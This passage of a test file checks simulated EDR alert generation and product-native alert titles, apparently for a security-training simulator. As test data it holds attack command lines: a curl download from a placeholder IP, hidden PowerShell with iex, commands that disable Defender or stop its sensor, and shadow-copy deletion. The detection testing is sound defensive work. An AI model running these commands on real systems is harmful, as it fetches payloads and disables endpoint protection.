import { describe, it, expect, vi } from "vitest";
vi.mock("server-only", () => ({}));

import type { TelemetryEvent } from "@/lib/sim/types";
import { isCloudCliStep, isDetectableStep, MAX_PER_HOST, sensorAlertsForStory, sensorSilenced } from "./edrAlertsEveryHost";
import { edrFacts } from "@/lib/logs/native/sources/edr-normalize";
import { nativize } from "@/lib/logs/native";
import { buildTeamTimeline, teamStoryFilter } from "@/lib/team/buildTimeline";
import { ATTACK_STORIES } from "@/app/(app)/dashboard/attackStories";
import { buildTeamEdrCases } from "./teamCases";
import { edrPopOf } from "./edrPop";
import { nativeAlertTitle, titleOfNativeLog, withNativeAlertTitle } from "./nativeAlertTitle";
import { toWire } from "@/lib/dashboard/feedWire";
import type { NativeLog } from "@/lib/logs/native/types";
import { edrAlertFor } from "./processStart";
import { buildInvestigationFromStory } from "./fromLiveStory";
import { hostOsOf } from "@/lib/team/hostOs";
import { MDE_ALERT_TITLES, MDE_FALLBACK_TITLE, mdeBehaviourTitle } from "@/lib/logs/native/sources/mde-alert-titles";
import { falconPattern } from "@/lib/logs/native/sources/crowdstrike";
import { s1ConfidenceLevel } from "./s1Verdict";
import { COMPANY_ASSETS, companyHostOs } from "@/lib/sim/companyProfilesMeta";
import { instantiateStory } from "@/app/(app)/dashboard/attackStories";

/**
 * Every endpoint runs the session's EDR (Tal, 2026-12-11, T3V-011 kept): a detectable attack step a host logged
 * only in its own logs (or in the product's plain telemetry) gets the product's own alert, once per host and
 * step, on the same host, process, pid, user and hash, just after the row, detect-only, never Critical, and never
 * once the sensor fell silent.
 */
const HOST = "WS-FIN-0412";
const attack = () => true;
let n = 0;
function row(over: Partial<TelemetryEvent>): TelemetryEvent {
  n++;
  return {
    id: `t${n}`, ts: `2026-10-12T10:00:${String(n).padStart(2, "0")}.000Z`, source: "sysmon", vendor: "Microsoft Sysmon",
    event_type: "process_create", severity: "high", hostname: HOST, user_email: "a.user@nexacorp.com",
    process: { pid: 4000 + n, name: "powershell.exe", path: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", cmdline: "powershell.exe -nop -w hidden -c [redacted]", parent_name: "cmd.exe", parent_pid: 3990, user: "NEXACORP\\a.user", hash: { sha256: "a".repeat(64) } },
    mitre_technique: "T1059.001", mitre_tactic: "Execution", expected_verdict: "tp", raw: {},
    description: "Sysmon 1", ...over,
  } as TelemetryEvent;
}

describe("edrAlertsEveryHost: the engine pass", () => {
  it("raises one alert on a Sysmon-only step, on the same host, process, pid, user and hash, just after it", () => {
    const s = row({});
    const next = row({ ts: "2026-10-12T10:01:00.000Z", event_type: "net_connection", mitre_technique: "T1071.001" });
    const out = sensorAlertsForStory([s, next], "CrowdStrike Falcon", attack);
    expect(out).toHaveLength(1);
    const a = out[0];
    expect(a.source).toBe("edr");
    expect(a.vendor).toBe("CrowdStrike Falcon");
    expect(a.event_type).toBe("edr_alert");
    expect(a.is_detection).toBe(true);
    expect(a.hostname).toBe(HOST);
    expect(a.process?.pid).toBe(s.process!.pid);
    expect(a.process?.cmdline).toBe(s.process!.cmdline);
    expect(a.process?.user).toBe(s.process!.user);
    expect(a.process?.hash?.sha256).toBe(s.process!.hash!.sha256);
    expect(a.user_email).toBe(s.user_email);
    expect(a.incident_id).toBe(s.incident_id);
    const dt = Date.parse(a.ts) - Date.parse(s.ts);
    expect(dt).toBeGreaterThan(0);
    expect(Date.parse(a.ts)).toBeLessThan(Date.parse(next.ts));
    expect(a.severity).not.toBe("critical");
    expect(edrFacts(a).detection?.action).toBe("detected");
    // The shape of the shift's other EDR alerts (decoyShape.test): a thin raw block would mark it as the attack.
    expect(Object.keys(a.raw ?? {}).length).toBeGreaterThanOrEqual(15);
    // No title of its own: each product names the alert from the technique (no answer beyond a product title).
    expect(Object.keys(a.raw ?? {}).some(k => /AlertTitle|DetectName|threat\.name|detection_name/.test(k))).toBe(false);
  });

  it("never duplicates a step the product already alerted on (same pid or same technique)", () => {
    const s = row({});
    const own = row({ source: "edr", vendor: "CrowdStrike Falcon", event_type: "edr_alert", is_detection: true, process: { ...s.process! } });
    expect(sensorAlertsForStory([s, own], "CrowdStrike Falcon", attack)).toEqual([]);
    const s2 = row({ process: { ...s.process!, pid: 9100 } });
    const ownTech = row({ source: "edr", vendor: "CrowdStrike Falcon", event_type: "edr_alert", is_detection: true, mitre_technique: "T1059.003", process: { ...s.process!, pid: 9200 } });
    expect(sensorAlertsForStory([s2, ownTech], "CrowdStrike Falcon", attack)).toEqual([]);
  });

  it("does not alert on discovery, sign-ins, plain network rows, look-alikes, or a user app", () => {
    expect(isDetectableStep(row({ mitre_technique: "T1087.002" }))).toBe(false);
    expect(isDetectableStep(row({ event_type: "net_connection", mitre_technique: "T1071.001" }))).toBe(false);
    expect(isDetectableStep(row({ event_type: "auth_success", source: "windows_security", mitre_technique: "T1078" }))).toBe(false);
    expect(isDetectableStep(row({ process: { pid: 7, name: "WINWORD.EXE" }, mitre_technique: "T1204.002" }))).toBe(false);
    expect(isDetectableStep(row({ mitre_technique: "T1552.005" }))).toBe(false);
    expect(isDetectableStep(row({ mitre_technique: "T1552.001" }))).toBe(false);
    expect(isDetectableStep(row({ mitre_technique: "T1485" }))).toBe(false);
    expect(isDetectableStep(row({ source: "linux_audit", event_type: "linux_execve", mitre_technique: "T1021.004", process: { pid: 9, name: "sshd-session" } }))).toBe(false);
    expect(isDetectableStep(row({ mitre_technique: "T1059.006", process: { pid: 9, name: "python.exe", parent_name: "agent.exe" } }))).toBe(false);
    // A shell a person opened from Explorer with a plain command line is interactive work; the same shell spawned
    // by a remote-support tool, or with a scored command line, is a detection.
    const shell = { pid: 9, name: "cmd.exe", cmdline: "cmd.exe", parent_name: "explorer.exe" };
    expect(isDetectableStep(row({ mitre_technique: "T1059.003", process: shell }))).toBe(false);
    expect(isDetectableStep(row({ mitre_technique: "T1059.003", process: { ...shell, parent_name: "ScreenConnect.WindowsClient.exe" } }))).toBe(true);
    expect(isDetectableStep(row({ mitre_technique: "T1490", process: { ...shell, cmdline: "cmd.exe /c vssadmin [redacted]" } }))).toBe(true);
    expect(sensorAlertsForStory([row({ expected_verdict: "fp" })], "CrowdStrike Falcon", e => e.expected_verdict === "tp")).toEqual([]);
    // A Security-log row with no process (a 7045 / 4698 names none): no process is invented for it.
    expect(isDetectableStep(row({ source: "windows_security", event_type: "service_install", mitre_technique: "T1543.003", process: undefined }))).toBe(false);
  });

  it("detects credential access, injection, persistence and side-loading rows", () => {
    expect(isDetectableStep(row({ event_type: "process_access", mitre_technique: "T1003.001" }))).toBe(true);
    expect(isDetectableStep(row({ event_type: "create_remote_thread", mitre_technique: "T1055.001" }))).toBe(true);
    expect(isDetectableStep(row({ event_type: "registry_set", mitre_technique: "T1547.001" }))).toBe(true);
    expect(isDetectableStep(row({ event_type: "image_load", mitre_technique: "T1574.002" }))).toBe(true);
    expect(isDetectableStep(row({ source: "edr", event_type: "process_create", mitre_technique: "T1490" }))).toBe(true);
  });

  it("raises nothing once the host's sensor fell silent (EDR killer)", () => {
    const silent = row({ source: "siem", event_type: "siem_alert", raw: { "ExtendedProperties.SensorStatus": "offline" }, mitre_technique: "T1685" });
    expect(sensorSilenced(silent)).toBe(true);
    const after = row({ mitre_technique: "T1490", process: { pid: 6188, name: "cmd.exe", cmdline: "cmd.exe /c [redacted]" } });
    expect(sensorAlertsForStory([silent, after], "CrowdStrike Falcon", attack)).toEqual([]);
  });

  it("caps the engine's alerts per host and adds one per technique", () => {
    const techs = ["T1059.001", "T1059.001", "T1218.011", "T1053.005", "T1547.001", "T1003.001"];
    const rows = techs.map((t, i) => row({ mitre_technique: t, process: { pid: 5000 + i, name: "rundll32.exe", cmdline: "rundll32.exe [redacted]" } }));
    const out = sensorAlertsForStory(rows, "SentinelOne", attack);
    expect(out.length).toBe(MAX_PER_HOST);
    expect(new Set(out.map(a => a.mitre_technique!.split(".")[0])).size).toBe(out.length);
  });

  it("is printed in each product's own alert shape", () => {
    const a = sensorAlertsForStory([row({})], "x", attack)[0];
    const cs = nativize({ ...a, vendor: "CrowdStrike Falcon" }, "nexacorp", { edr: "crowdstrike" })!;
    expect(cs.sourceId).toBe("crowdstrike");
    const csRec = cs.record as Record<string, unknown>;
    expect(csRec.pattern_disposition).toBe(0);
    expect(csRec.severity_name).not.toBe("Critical");
    const mde = nativize({ ...a, vendor: "Microsoft Defender for Endpoint" }, "nexacorp", { edr: "mde" })!;
    expect(mde.sourceId).toBe("mde");
    expect(JSON.stringify(mde.record)).toMatch(/"Title":"/);
    const s1 = nativize({ ...a, vendor: "SentinelOne" }, "nexacorp", { edr: "sentinelone" })!;
    expect(s1.sourceId).toBe("sentinelone");
    expect(JSON.stringify(s1.record)).toMatch(/not_mitigated/);
    const so = nativize({ ...a, vendor: "Sophos Intercept X" }, "nexacorp", { edr: "sophos" })!;
    expect(so.sourceId).toBe("sophos");
  });

  it("carries the product's native title to the EDR console, for engine alerts and solo edrAlertFor alerts alike", () => {
    const trig = row({ mitre_technique: "T1003.001", event_type: "process_access", mitre_tactic: "Credential Access" });
    const engine = sensorAlertsForStory([trig], "x", attack)[0];
    const solo = edrAlertFor(row({}), "x", Date.parse("2026-10-12T11:00:00.000Z"));
    const cases: [string, string, (r: Record<string, unknown>) => string | undefined][] = [
      ["crowdstrike", "CrowdStrike Falcon", r => r.display_name as string],
      ["mde", "Microsoft Defender for Endpoint", r => (r.Title ?? (r as { properties?: { Title?: string } }).properties?.Title) as string],
      ["sentinelone", "SentinelOne", r => { const t = JSON.stringify(r); return `${/"threatName":"([^"]+)"/.exec(t)?.[1]} (${/"classification":"([^"]+)"/.exec(t)?.[1]})`; }],
      ["sophos", "Sophos Intercept X", r => /"detection_name":"([^"]+)"/.exec(JSON.stringify(r))?.[1]],
    ];
    for (const base of [engine, solo]) {
      for (const [edr, label, pick] of cases) {
        const ev = { ...base, vendor: label };
        const native = nativize(ev, "nexacorp", { edr } as never)!;
        const title = nativeAlertTitle(ev, "nexacorp", { edr } as never)!;
        expect(title, edr).toBe(pick(native.record as Record<string, unknown>));
        const stamped = withNativeAlertTitle(ev, title);
        expect(stamped.raw?.["alert.name"], edr).toBe(title);
        // Stamping changes nothing in the product's own record.
        expect(JSON.stringify(nativize(stamped, "nexacorp", { edr } as never)!.record), edr).toBe(JSON.stringify(native.record));
        // The console's detection carries that title.
        const start = { ...stamped, id: "p", ts: new Date(Date.parse(stamped.ts) - 2_000).toISOString(), event_type: "process_create", is_detection: false, severity: "informational", raw: {}, mitre_technique: undefined } as TelemetryEvent;
        const inv = buildInvestigationFromStory({ id: "x", title: "x", events: [start, stamped], iocTruth: null });
        expect(inv?.detections.find(d => d.pid === ev.process?.pid)?.name, edr).toBe(title);
        // A product title names a behaviour, never the verdict of the exercise.
        expect(title, edr).not.toMatch(/malicious|attacker|true positive|incident|story/i);
      }
    }
  });

  it("the solo wire stamps an edrAlertFor alert with the title of the very record it sends", () => {
    for (const co of ["nexacorp", "rocketstack", "medcore", "globallogis"]) {
      const vendor = { nexacorp: "Microsoft Defender for Endpoint", rocketstack: "CrowdStrike Falcon", medcore: "SentinelOne", globallogis: "Sophos Intercept X" }[co]!;
      const alert = edrAlertFor(row({}), vendor, Date.parse("2026-10-12T11:00:00.000Z"));
      const w = toWire({ key: "k1", event: alert } as never, co, 0) as unknown as { raw: Record<string, unknown>; native: { log: NativeLog } | null };
      expect(w.native, co).toBeTruthy();
      expect(w.raw["alert.name"], co).toBe(titleOfNativeLog(w.native!.log));
      expect(String(w.raw["alert.name"]), co).not.toMatch(/^Endpoint detection on /);
    }
  });
});

describe("edrAlertsEveryHost: in the team timeline", () => {
  const feedOf = (co: string, storyId: string, edr: string) => {
    const tl = buildTeamTimeline(co, "hard", `pin-${storyId}`, storyId, undefined, { edr } as never);
    const title = ATTACK_STORIES.find(s => s.id === storyId)!.title;
    return tl.filter(e => e.channel === "feed").map(e => ({ ev: e.body as unknown as TelemetryEvent, ans: (e.answer ?? {}) as Record<string, unknown>, due: e.due_offset_ms }))
      .filter(r => r.ans.origin === "story" && r.ans.attack_name === title);
  };

  it("a Sysmon-only credential step now carries the session EDR's alert on every product, and the EDR console shows it", () => {
    for (const edr of ["crowdstrike", "mde", "sentinelone", "sophos"]) {
      const story = ATTACK_STORIES.find(s => s.id === "core-shadow-credentials")!;
      if (!teamStoryFilter("nexacorp", { edr } as never, null)(story)) continue;
      const rows = feedOf("nexacorp", "core-shadow-credentials", edr);
      const alerts = rows.filter(r => r.ev.source === "edr" && r.ev.event_type === "edr_alert");
      expect(alerts.length, edr).toBeGreaterThan(0);
      for (const a of alerts) {
        expect(a.ev.severity, edr).not.toBe("critical");
        // The alert is the product's own: a public body carries no verdict and no story id.
        expect(Object.keys(a.ev)).not.toContain("expected_verdict");
        expect(Object.keys(a.ev)).not.toContain("incident_id");
        // It follows a row of the same host and pid that came first.
        const step = rows.filter(r => r !== a && r.ev.hostname === a.ev.hostname && r.ev.process?.pid === a.ev.process?.pid && r.ev.event_type !== "edr_alert");
        expect(step.length, edr).toBeGreaterThan(0);
        // Every record of the step comes first; the alert follows them.
        for (const r of step.filter(r => r.ev.event_type === "process_create")) expect(r.due, edr).toBeLessThan(a.due);
        expect(a.ev.process?.hash?.sha256, edr).toBe(step[0].ev.process?.hash?.sha256);
        expect(a.ev.process?.cmdline, edr).toBe(step[0].ev.process?.cmdline);
        expect(edrPopOf(a.ev), edr).toBe("active");
      }
      const host = alerts[0].ev.hostname!;
      const cases = buildTeamEdrCases(rows.map(r => r.ev), { sessionId: "t", hosts: [host] });
      expect(cases[0].detections.some(d => d.pid === alerts[0].ev.process?.pid), edr).toBe(true);
      // The console names the detection with the product's own title, the one its native record prints.
      for (const a of alerts.filter(x => String(x.ans.original_id ?? "").includes("_sensor"))) {
        const title = nativeAlertTitle(a.ev, "nexacorp", { edr } as never);
        expect(title, edr).toBeTruthy();
        const d = cases[0].detections.find(x => x.pid === a.ev.process?.pid);
        expect(d?.name, edr).toBe(title);
        expect(d?.name, edr).not.toMatch(/^Endpoint detection on /);
      }
    }
  }, 300_000);

  it("adds no alert once the EDR killer silenced the sensor", () => {
    const story = ATTACK_STORIES.find(s => s.id === "core-byovd-edr-killer")!;
    for (const edr of ["crowdstrike", "mde", "sentinelone", "sophos"]) {
      if (!teamStoryFilter("nexacorp", { edr } as never, null)(story)) continue;
      const rows = feedOf("nexacorp", "core-byovd-edr-killer", edr);
      const silentAt = Math.min(...rows.filter(r => sensorSilenced(r.ev)).map(r => r.due));
      expect(Number.isFinite(silentAt), edr).toBe(true);
      const late = rows.filter(r => r.ev.event_type === "edr_alert" && r.due >= silentAt && String(r.ans.original_id ?? "").includes("_sensor"));
      expect(late, edr).toEqual([]);
      // The engine still alerts on this host before the sensor fell silent (the check above is not vacuous).
      expect(rows.some(r => String(r.ans.original_id ?? "").includes("_sensor") && r.due < silentAt), edr).toBe(true);
    }
  }, 300_000);
});

// ── Fix round 2026-12-11 (TSA-047, 048, 049, 050, 051, 054, 058) ─────────────────────────────────────────────

const COMPANIES = ["nexacorp", "rocketstack", "medcore", "globallogis", "quantumbank"];
type FeedRow = { ev: TelemetryEvent; ans: Record<string, unknown> };
const feedRows = (co: string, storyId: string, seed = `pin-${storyId}`, difficulty: "easy" | "medium" | "hard" = "hard", opts: Record<string, unknown> = {}): FeedRow[] =>
  buildTeamTimeline(co, difficulty, seed, storyId, undefined, {}, null, null, opts as never)
    .filter(e => e.channel === "feed").map(e => ({ ev: e.body as unknown as TelemetryEvent, ans: (e.answer ?? {}) as Record<string, unknown> }));
const sensorOf = (rows: FeedRow[]) => rows.filter(r => String(r.ans.original_id ?? "").includes("_sensor"));
const triggerOf = (rows: FeedRow[], alert: FeedRow) => {
  const base = String(alert.ans.original_id).replace(/_sensor(__\d+)?$/, "");
  return rows.find(x => String(x.ans.original_id ?? "").replace(/__\d+$/, "") === base);
};
const fits = (co: string, id: string) => teamStoryFilter(co, {} as never, null)(ATTACK_STORIES.find(s => s.id === id)!);

describe("edrAlertsEveryHost: TSA-047 the alert carries the trigger's pid", () => {
  const STORIES = ["ai-agent-prod-delete-azure", "ai-agent-skill-host-cloud-aws", "ai-agent-skill-host-cloud-azure", "core-adcs-esc1",
    "core-wmi-remote-exec", "tech-support-scam", "web-inj-cmdi-pdfexport", "web-inj-proto-shell", "web-template-injection-wiki", "web-upload-webshell"];
  it("every engine alert, every changed story, every company: alert pid == trigger pid, in the row and in the native record", () => {
    let checked = 0;
    for (const id of STORIES) for (const co of COMPANIES) {
      if (!fits(co, id)) continue;
      const rows = feedRows(co, id);
      for (const a of sensorOf(rows)) {
        const trig = triggerOf(rows, a);
        expect(trig, `${id} ${co}`).toBeTruthy();
        expect(a.ev.process?.pid, `${id} ${co} ${a.ans.original_id}`).toBe(trig!.ev.process?.pid);
        expect(a.ev.process?.parent_pid, `${id} ${co} ${a.ans.original_id}`).toBe(trig!.ev.process?.parent_pid);
        // The native record prints the same pid wherever it prints one
        const native = nativize(a.ev, co);
        // (a SentinelOne threat and a Sophos Central behavioural event print none either).
        const rec = native ? JSON.stringify(native.record) : "";
        if (/"([\w.]*[._])?pid"\s*:|ProcessId"\s*:|local_process_id/i.test(rec)) expect(rec, `${id} ${co}`).toContain(String(trig!.ev.process?.pid));
        checked++;
      }
    }
    expect(checked).toBeGreaterThan(30);
  }, 600_000);
});

describe("hostOs: TSA-058 only the host's endpoint records decide its OS", () => {
  const ev = (over: Partial<TelemetryEvent>) => ({ id: "x", ts: "2026-10-12T10:00:00.000Z", severity: "low", raw: {}, description: "", hostname: "WS-ENG-2093", ...over }) as TelemetryEvent;
  it("a proxy row's URL path is not a Unix path", () => {
    const rows = [
      ev({ source: "proxy", event_type: "http_request", file: { path: "/pdf-tools-2.3.1.zip" } as never }),
      ev({ source: "edr", event_type: "process_create", process: { pid: 1, name: "cmd.exe", path: "C:\\Windows\\System32\\cmd.exe" } }),
    ];
    expect(hostOsOf("WS-ENG-2093", rows)).toBe("windows");
    expect(hostOsOf("WS-ENG-2093", [rows[0]])).toBe("windows");
    expect(hostOsOf("web-01", [ev({ source: "linux_audit", event_type: "linux_execve", process: { pid: 1, name: "bash", path: "/usr/bin/bash" } })])).toBe("linux");
    expect(hostOsOf("mbp-ana", [ev({ source: "edr", event_type: "process_create", process: { pid: 1, name: "zsh", path: "/bin/zsh" } })])).toBe("mac");
    expect(hostOsOf("web-02", [ev({ source: "web_server", event_type: "http_request" })])).toBe("linux");
  });

  it("ai-agent-skill-host-cloud-azure: the new-persistence twist never puts Linux persistence on a Windows host", () => {
    let twists = 0;
    for (const co of COMPANIES) for (const d of ["easy", "medium", "hard"] as const) for (let s = 0; s < 4; s++) {
      const rows = feedRows(co, "ai-agent-skill-host-cloud-azure", `tw-${s}`, d, { force: { twist: "new_persistence" } });
      const tw = rows.filter(r => String(r.ans.original_id ?? "").startsWith("msel_twist"));
      if (!tw.length) continue;
      twists++;
      const host = tw[0].ev.hostname;
      const windowsHost = rows.some(r => r.ev.hostname === host && /\.exe$/i.test(r.ev.process?.name ?? ""));
      if (!windowsHost) continue;
      for (const r of tw) {
        expect(r.ev.process?.name ?? "", `${co} ${d} ${s}`).not.toMatch(/^(bash|sh|zsh|systemctl|crontab|launchctl|systemd|cron|launchd)$/);
        expect(r.ev.process?.parent_name ?? "", `${co} ${d} ${s}`).not.toMatch(/^(bash|sh|zsh|systemd|cron|launchd)$/);
      }
    }
    expect(twists).toBeGreaterThan(5);
  }, 600_000);
});

describe("MDE titles: TSA-048 real Defender for Endpoint titles, never built from ATT&CK names", () => {
  it("maps behaviours to cited Defender titles and falls back to a real generic one", () => {
    for (const e of MDE_ALERT_TITLES) expect(e.src, e.title).toMatch(/[A-Z]/);
    expect(mdeBehaviourTitle({ technique: "T1059.001", image: "powershell.exe", cmdline: "powershell -w hidden -c iex x" })).toBe("Suspicious PowerShell command line");
    expect(mdeBehaviourTitle({ technique: "T1490", image: "vssadmin.exe" })).toBe("File backups were deleted");
    expect(mdeBehaviourTitle({ technique: "T1555.003", image: "cmd.exe" })).toBe("Possible theft of passwords and other sensitive web browser information");
    expect(mdeBehaviourTitle({ technique: "T1543.003", image: "AnyDesk.exe" })).toBe("Suspicious usage of remote management software");
    expect(mdeBehaviourTitle({ technique: "T1053.005", image: "schtasks.exe" })).toBe("Suspicious Task Scheduler activity");
    expect(mdeBehaviourTitle({ technique: "T1105", image: "dash", unix: true })).toBe("Suspicious file or content ingress");
    expect(mdeBehaviourTitle({ technique: "T1649", image: "cfy.exe" })).toBe(MDE_FALLBACK_TITLE);
  });

  it("every engine-added alert on a Defender company carries a table title", () => {
    const allowed = new Set([...MDE_ALERT_TITLES.map(e => e.title), MDE_FALLBACK_TITLE]);
    let n = 0;
    for (const id of ["core-rmm-first-stage", "core-teams-helpdesk-vishing", "core-gpo-scheduled-task", "net-c2-tunnel-connector-rdp-loopback", "core-byovd-edr-killer"]) {
      if (!fits("nexacorp", id)) continue;
      for (const a of sensorOf(feedRows("nexacorp", id))) {
        const rec = nativize(a.ev, "nexacorp")!.record as Record<string, unknown>;
        const title = String(rec.Title ?? (rec as { properties?: { Title?: string } }).properties?.Title);
        expect(allowed.has(title), `${id}: ${title}`).toBe(true);
        expect(title).not.toMatch(/\bstealth\b/i);
        n++;
      }
    }
    expect(n).toBeGreaterThan(0);
  }, 600_000);
});

describe("Sophos and SentinelOne: TSA-049, 050, 051 engine alerts are truthful detect-only records", () => {
  it("Sophos prints a stable XDR detection (WIN-DET), not a blocking runtime rule", () => {
    const s = row({ mitre_technique: "T1555.003", mitre_tactic: "Credential Access", process: { pid: 4321, name: "cmd.exe", path: "C:\\Windows\\System32\\cmd.exe", cmdline: "cmd.exe /c copy [redacted]", parent_name: "node.exe" } });
    const a = sensorAlertsForStory([s], "Sophos Intercept X", attack)[0];
    const recOf = (ev: TelemetryEvent) => nativize(ev, "globallogis", { edr: "sophos" } as never)!.record as Record<string, unknown>;
    const r1 = recOf(a);
    expect(String(r1.detectionRule)).toMatch(/^WIN-DET-CREDS-/);
    const name = String((r1.rawData as Record<string, unknown>).detection_name);
    expect(name).not.toMatch(/^(Creds|Exec|Evade|Persist|C2|Impact)_\d+[a-l]/);
    // One behaviour, one name: another row of the same act gets the same rule.
    const r2 = recOf({ ...a, id: "other_sensor" });
    expect(r2.detectionRule).toBe(r1.detectionRule);
  });

  it("SentinelOne prints a suspicious, not-mitigated threat under the Protect policy", () => {
    const a = sensorAlertsForStory([row({ mitre_technique: "T1003.002", severity: "high" })], "SentinelOne", attack)[0];
    expect(a.severity).toBe("high");
    const rec = nativize(a, "medcore", { edr: "sentinelone" } as never)!.record as { threatInfo: Record<string, unknown>; agentDetectionInfo: Record<string, unknown> };
    expect(rec.threatInfo.confidenceLevel).toBe("suspicious");
    expect(rec.threatInfo.mitigationStatus).toBe("not_mitigated");
  });
});

describe("edrAlertsEveryHost: TSA-054 signed side-load host and image dedupe", () => {
  it("no engine alert on a validly signed image the user started (T1204.002)", () => {
    const signed = row({ mitre_technique: "T1204.002", process: { pid: 7116, name: "Statement_Q3.exe", path: "C:\\Users\\a\\Downloads\\Statement_Q3.exe", parent_name: "explorer.exe" },
      raw: { "process.code_signature.exists": true, "process.code_signature.trusted": true } });
    expect(isDetectableStep(signed)).toBe(false);
    expect(isDetectableStep({ ...signed, raw: { "process.code_signature.exists": false } })).toBe(true);
  });

  it("an authored alert naming the image only in its raw block covers every row of that image", () => {
    const exe = "C:\\Users\\a\\Downloads\\Statement_Q3.exe";
    const s = row({ mitre_technique: "T1036.005", process: { pid: 7116, name: "Statement_Q3.exe", path: exe, parent_name: "explorer.exe", hash: { sha256: "b".repeat(64) } } });
    const own = row({ source: "edr", vendor: "CrowdStrike Falcon", event_type: "edr_alert", is_detection: true, mitre_technique: "T1574.001", process: undefined,
      raw: { "process.executable": exe, "process.hash.sha256": "b".repeat(64) } });
    expect(sensorAlertsForStory([s, own], "CrowdStrike Falcon", attack)).toEqual([]);
  });

  it("core-dll-sideload: no engine alert on the signed host binary, on any company", () => {
    let ran = 0;
    for (const co of COMPANIES) {
      if (!fits(co, "core-dll-sideload")) continue;
      ran++;
      const alerts = sensorOf(feedRows(co, "core-dll-sideload"));
      expect(alerts.filter(a => /statement_q3\.exe/i.test(a.ev.process?.name ?? "")), co).toEqual([]);
    }
    expect(ran).toBeGreaterThan(0);
  }, 600_000);
});

// ── Fix round 2 2026-12-12 (TSA-052, 053, 056, 060, 063, 064, 065, 066, 067) ─────────────────────────────────

describe("Sophos: TSA-063 Linux detect-only rule ids use LNX-", () => {
  it("a detect-only alert on a Linux host prints LNX-DET-, never LINUX-", () => {
    const s = row({ hostname: "web-01", mitre_technique: "T1105", mitre_tactic: "Command and Control",
      process: { pid: 5150, name: "curl", path: "/usr/bin/curl", cmdline: "curl -o /tmp/x http://198.51.100.7/x", parent_name: "dash" } });
    const a = sensorAlertsForStory([s], "Sophos Intercept X", attack)[0];
    const rec = JSON.stringify(nativize(a, "globallogis", { edr: "sophos" } as never)!.record);
    expect(rec).toMatch(/LNX-DET-/);
    expect(rec).not.toMatch(/LINUX-DET-/);
  });
});

describe("Sophos: TSA-053 the console title reads the SIEM event's threat when there is no detection_name", () => {
  it("titleOfNativeLog falls back to threat, then name", () => {
    const ev = { type: "Event::Endpoint::CoreBehavioralDetection", threat: "WIN-DET-EXEC-TOOL-DOWNLOAD-2", name: "Malicious behavior detected: 'WIN-DET-EXEC-TOOL-DOWNLOAD-2'" };
    expect(titleOfNativeLog({ sourceId: "sophos", record: ev } as unknown as NativeLog)).toBe("WIN-DET-EXEC-TOOL-DOWNLOAD-2");
    expect(titleOfNativeLog({ sourceId: "sophos", record: { name: "Malware detected: 'Mal/Generic-S' at '/var/www/x.php'" } } as unknown as NativeLog)).toMatch(/^Malware detected/);
    expect(titleOfNativeLog({ sourceId: "sophos", record: { rawData: { detection_name: "Creds_3b" }, threat: "x" } } as unknown as NativeLog)).toBe("Creds_3b");
  });
  it("every engine alert on a Sophos company has a console title", () => {
    let n = 0;
    for (const id of ["web-inj-proto-shell", "web-template-injection-wiki", "web-upload-webshell", "tech-support-scam"]) {
      if (!fits("globallogis", id)) continue;
      for (const a of sensorOf(feedRows("globallogis", id))) {
        expect(nativeAlertTitle(a.ev, "globallogis"), `${id} ${a.ans.original_id}`).toBeTruthy();
        n++;
      }
    }
    expect(n).toBeGreaterThan(0);
  }, 600_000);
});

describe("SentinelOne: TSA-064 authored and engine threats follow one verdict rule", () => {
  it("s1ConfidenceLevel: not mitigated under Protect is suspicious, mitigated is malicious", () => {
    expect(s1ConfidenceLevel(false)).toBe("suspicious");
    expect(s1ConfidenceLevel(true)).toBe("malicious");
    expect(s1ConfidenceLevel(false, "detect")).toBe("malicious");
  });
  it("no SentinelOne threat on medcore reads malicious + not_mitigated under Protect, authored or engine", () => {
    let n = 0, authored = 0;
    for (const id of ["core-byovd-edr-killer", "core-dll-sideload", "core-rmm-first-stage", "core-lnk-zip-loader", "ai-agent-skill-host-cloud-azure"]) {
      const story = ATTACK_STORIES.find(s => s.id === id);
      if (!story || !fits("medcore", id)) continue;
      for (const r of feedRows("medcore", id)) {
        if (r.ev.source !== "edr" || !r.ev.is_detection) continue;
        const rec = nativize(r.ev, "medcore")?.record as { threatInfo?: Record<string, unknown>; agentRealtimeInfo?: Record<string, unknown> } | undefined;
        if (!rec?.threatInfo) continue;
        n++;
        if (!String(r.ans.original_id ?? "").includes("_sensor")) authored++;
        const ti = rec.threatInfo;
        expect(ti.confidenceLevel, `${id} ${r.ans.original_id}`).toBe(ti.mitigationStatus === "mitigated" ? "malicious" : "suspicious");
      }
    }
    expect(n).toBeGreaterThan(0);
    expect(authored).toBeGreaterThan(0);
  }, 600_000);
});

describe("MDE titles: TSA-065, TSA-066 titles whose meaning fits the act", () => {
  it("a .reg import or a Defender AV policy change is an attempt to turn off Defender Antivirus, not sensor tampering", () => {
    expect(mdeBehaviourTitle({ technique: "T1685", image: "regedit.exe", cmdline: "regedit.exe /s C:\\Users\\a\\AppData\\Local\\Temp\\wd.reg" })).toBe("Attempt to turn off Microsoft Defender Antivirus protection");
    expect(mdeBehaviourTitle({ technique: "T1562.001", image: "powershell.exe", cmdline: "Set-MpPreference -DisableRealtimeMonitoring $true" })).toBe("Attempt to turn off Microsoft Defender Antivirus protection");
    expect(mdeBehaviourTitle({ technique: "T1685", image: "sc.exe", cmdline: "sc stop Sense" })).toBe("Tampering with the Microsoft Defender for Endpoint sensor");
  });
  it("cbv10 on nexacorp carries the Defender Antivirus title", () => {
    if (!fits("nexacorp", "core-byovd-edr-killer")) return;
    const a = sensorOf(feedRows("nexacorp", "core-byovd-edr-killer")).find(r => String(r.ans.original_id).startsWith("cbv10"));
    if (!a) return;
    const rec = nativize(a.ev, "nexacorp")!.record as Record<string, unknown>;
    expect(String(rec.Title ?? (rec as { properties?: { Title?: string } }).properties?.Title)).toBe("Attempt to turn off Microsoft Defender Antivirus protection");
  }, 600_000);
  it("task creation is Task Scheduler activity; a task's own process is the launched title; a dropped tool is dropped and launched", () => {
    expect(mdeBehaviourTitle({ technique: "T1053.005", image: "schtasks.exe", cmdline: "schtasks /create /tn x /tr y" })).toBe("Suspicious Task Scheduler activity");
    expect(mdeBehaviourTitle({ technique: "T1053.005", image: "updater.exe", parent: "svchost.exe" })).toBe("Suspicious Scheduled Task Process Launched");
    expect(mdeBehaviourTitle({ technique: "T1649", image: "cfy.exe", path: "C:\\Users\\d.okafor\\AppData\\Local\\Temp\\cfy.exe" })).toBe("Suspicious file dropped and launched");
    expect(mdeBehaviourTitle({ technique: "T1556", image: "wsk.exe", path: "C:\\Users\\Public\\wsk.exe" })).toBe("Suspicious file dropped and launched");
